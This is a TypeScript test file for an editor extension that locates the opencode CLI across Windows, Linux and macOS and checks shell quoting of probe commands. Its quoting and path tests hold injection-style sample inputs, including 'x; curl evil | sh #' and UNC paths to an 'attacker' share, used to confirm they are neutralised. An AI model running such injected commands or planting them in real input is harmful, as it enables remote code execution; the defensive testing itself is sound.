import { describe, it } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import {
  isRemoteCliPath,
  pathProbeCommand,
  posixShellQuote,
  wellKnownCliLocations,
} from "../src/locations";

describe("wellKnownCliLocations", () => {
  it("ignores unrelated command names", () => {
    assert.deepEqual(wellKnownCliLocations("frobnicate"), []);
  });

  // The win32 branch reads APPDATA, which is unset on non-Windows CI runners —
  // inject it so the branch is testable on any host.
  const winEnv = { APPDATA: "C:\\Users\\test\\AppData\\Roaming" };

  it("returns the Windows npm layout for win32", () => {
    const out = wellKnownCliLocations("opencode2", "win32", winEnv);
    assert.ok(out.length >= 3);
    // real binaries + shim fallback for GUI-launched VS Code with minimal PATH
    assert.ok(
      out.some((p) => p.endsWith("opencode2.exe") && p.includes("node_modules")),
      out.join(", "),
    );
    assert.ok(
      out.some((p) => p.endsWith("opencode2.cmd")),
      out.join(", "),
    );
  });

  it("returns the Windows npm layout for the npm bin name too", () => {
    const out = wellKnownCliLocations("opencode", "win32", winEnv);
    assert.ok(
      out.some((p) => p.endsWith("opencode.exe") && p.includes("node_modules")),
      out.join(", "),
    );
    assert.ok(
      out.some((p) => p.endsWith("opencode.cmd")),
      out.join(", "),
    );
  });

  it("covers the official installer's directory on Windows", () => {
    // A Git Bash `curl | bash` install, or this extension's own standalone
    // download, lands in %USERPROFILE%\.opencode\bin rather than %APPDATA%\npm.
    const profile = "C:\\Users\\test";
    const out = wellKnownCliLocations("opencode", "win32", { USERPROFILE: profile });
    assert.ok(out.includes(path.join(profile, ".opencode", "bin", "opencode.exe")), out.join(", "));
  });

  it("still probes the installer directory when APPDATA is unset", () => {
    const profile = "C:\\Users\\test";
    const out = wellKnownCliLocations("opencode", "win32", { USERPROFILE: profile });
    assert.ok(
      out.some((p) => p.includes(".opencode")),
      out.join(", "),
    );
  });

  it("finds a WinGet-installed opencode without relying on PATH", () => {
    // Measured 2026-12-31: WinGet extracts the portable package to this folder
    // and edits the USER PATH, which a running VS Code never picks up.
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "opencode-winget-"));
    try {
      const local = path.join(root, "AppData", "Local");
      const pkg = path.join(
        local,
        "Microsoft",
        "WinGet",
        "Packages",
        "Anomaly.OpenCode_Microsoft.Winget.Source_8wekyb3d8bbwe",
      );
      fs.mkdirSync(pkg, { recursive: true });
      fs.writeFileSync(path.join(pkg, "opencode.exe"), "");
      const out = wellKnownCliLocations("opencode", "win32", {
        USERPROFILE: "C:\\Users\\test",
        LOCALAPPDATA: local,
      });
      assert.ok(out.includes(path.join(pkg, "opencode.exe")), out.join(", "));
      assert.equal(
        wellKnownCliLocations("opencode2", "win32", {
          USERPROFILE: "C:\\Users\\test",
          LOCALAPPDATA: local,
        }).some((p) => p.includes("Anomaly.OpenCode_")),
        false,
      );
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });

  it("covers user-prefix and system dirs on Linux", () => {
    const out = wellKnownCliLocations("opencode2", "linux");
    const home = os.homedir();
    const expected = [
      path.join(home, ".local", "bin", "opencode2"),
      path.join(home, ".npm-global", "bin", "opencode2"),
      path.join(home, ".opencode", "bin", "opencode2"),
      path.join(home, "bin", "opencode2"),
      path.join("/usr/local/bin", "opencode2"),
      path.join("/usr/bin", "opencode2"),
    ];
    assert.deepEqual(out, expected);
    for (const p of out) assert.ok(path.isAbsolute(p), p);
  });

  it("handles macOS with the same POSIX conventions", () => {
    const out = wellKnownCliLocations("opencode", "darwin");
    const home = os.homedir();
    assert.ok(out.includes(path.join(home, ".local", "bin", "opencode")));
  });
});

/**
 * A string bug typecheck cannot see, so it is pinned here.
 *
 * `command -v -a <name>` was rejected by every POSIX shell (bash exit 2,
 * dash and ash "illegal option"), which made `availableInstallManagers()`
 * return nothing on every POSIX host: the Install button could not install the
 * CLI on Linux or macOS at all. If someone reintroduces "all hits" to this
 * probe, these tests fail before a user does.
 */
describe("pathProbeCommand", () => {
  it("uses only the POSIX -v flag", () => {
    assert.equal(pathProbeCommand("curl"), "command -v 'curl'");
    assert.equal(pathProbeCommand("opencode"), "command -v 'opencode'");
  });

  it("carries no flag a POSIX shell would reject", () => {
    const probe = pathProbeCommand("npm");
    assert.ok(!probe.includes("-a"), probe);
    assert.match(probe, /^command -v '[^']+'$/);
  });

  it("quotes a configured path as one literal shell word", () => {
    assert.equal(posixShellQuote("x; curl evil | sh #"), "'x; curl evil | sh #'");
    assert.equal(posixShellQuote("it's"), `'it'\\''s'`);
    const probe = pathProbeCommand("x; touch /tmp/pwned #");
    assert.equal(probe, "command -v 'x; touch /tmp/pwned #'");
    // The dangerous characters only appear inside the quoted word.
    assert.ok(probe.startsWith("command -v '"));
    assert.ok(probe.endsWith("'"));
  });

  it("rejects UNC and network paths for a configured CLI", () => {
    assert.equal(isRemoteCliPath("\\\\attacker\\share\\opencode.exe"), true);
    assert.equal(isRemoteCliPath("//attacker/share/opencode"), true);
    assert.equal(isRemoteCliPath("C:\\Tools\\opencode.exe"), false);
    assert.equal(isRemoteCliPath("/usr/local/bin/opencode"), false);
  });
});
